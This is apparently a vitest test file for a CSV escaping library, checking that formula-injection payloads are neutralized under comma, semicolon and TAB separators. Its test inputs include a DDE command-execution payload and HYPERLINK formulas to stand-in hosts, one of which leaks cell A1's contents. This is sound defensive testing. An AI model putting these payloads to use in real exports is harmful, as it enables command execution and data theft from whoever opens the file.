import { describe, expect, it } from "vitest";
import { buildCsv, escapeCsvCell } from "@/lib/csv";

describe("CSV encoding", () => {
  it("quotes delimiters and neutralizes whitespace-prefixed formula payloads", () => {
    expect(escapeCsvCell("ordinary")).toBe("ordinary");
    expect(escapeCsvCell("line,break")).toBe('"line,break"');
    expect(escapeCsvCell("\r=cmd|' /C calc'!A0")).toBe('"\'\r=cmd|\' /C calc\'!A0"');
    expect(escapeCsvCell("\uFEFF=HYPERLINK(\"https://evil.test\")")).toBe('"\'\uFEFF=HYPERLINK(""https://evil.test"")"');
    expect(buildCsv([["Name"], ["  @SUM(1,2)"]])).toBe("Name\n\"'  @SUM(1,2)\"");
  });
});

/**
 * A tiny RFC 4180 style splitter for one line: quoted fields keep separators
 * literally, as `;` and TAB separated spreadsheet readers do.
 */
function fieldsWhenSplitOn(line: string, separator: string): string[] {
  const out: string[] = [];
  let field = "";
  let quoted = false;
  for (let i = 0; i < line.length; i += 1) {
    const ch = line[i]!;
    if (quoted) {
      if (ch === '"' && line[i + 1] === '"') { field += '"'; i += 1; }
      else if (ch === '"') quoted = false;
      else field += ch;
    } else if (ch === '"' && field === "") quoted = true;
    else if (ch === separator) { out.push(field); field = ""; }
    else field += ch;
  }
  out.push(field);
  return out;
}

const STARTS_FORMULA = /^[\p{White_Space}\p{Cc}\p{Cf}]*[=+\-@]/u;

describe("CSV cells under ; and TAB separated readers", () => {
  it.each([
    "Ada;=HYPERLINK(\"https://evil.example/?\"&A1,\"click\")",
    "Ada;+1+1",
    "Ada;@SUM(1,1)",
    "Ada\t=1+1",
    "Ada; =1+1",
  ])("never starts a formula in any field of %j", (value) => {
    const line = buildCsv([["Name", value]]);
    for (const separator of [";", "\t", ","]) {
      for (const field of fieldsWhenSplitOn(line, separator)) {
        expect(STARTS_FORMULA.test(field), `${JSON.stringify(separator)} field ${JSON.stringify(field)} of ${JSON.stringify(line)}`).toBe(false);
      }
    }
  });

  it("quotes ; and TAB and leaves ordinary values alone", () => {
    expect(escapeCsvCell("a;b")).toBe('"a;b"');
    expect(escapeCsvCell("a\tb")).toBe('"a\tb"');
    expect(escapeCsvCell("Ada;=1")).toBe("\"Ada;'=1\"");
    expect(escapeCsvCell("=1+1")).toBe("'=1+1");
    expect(escapeCsvCell("plain - text")).toBe("plain - text");
  });
});
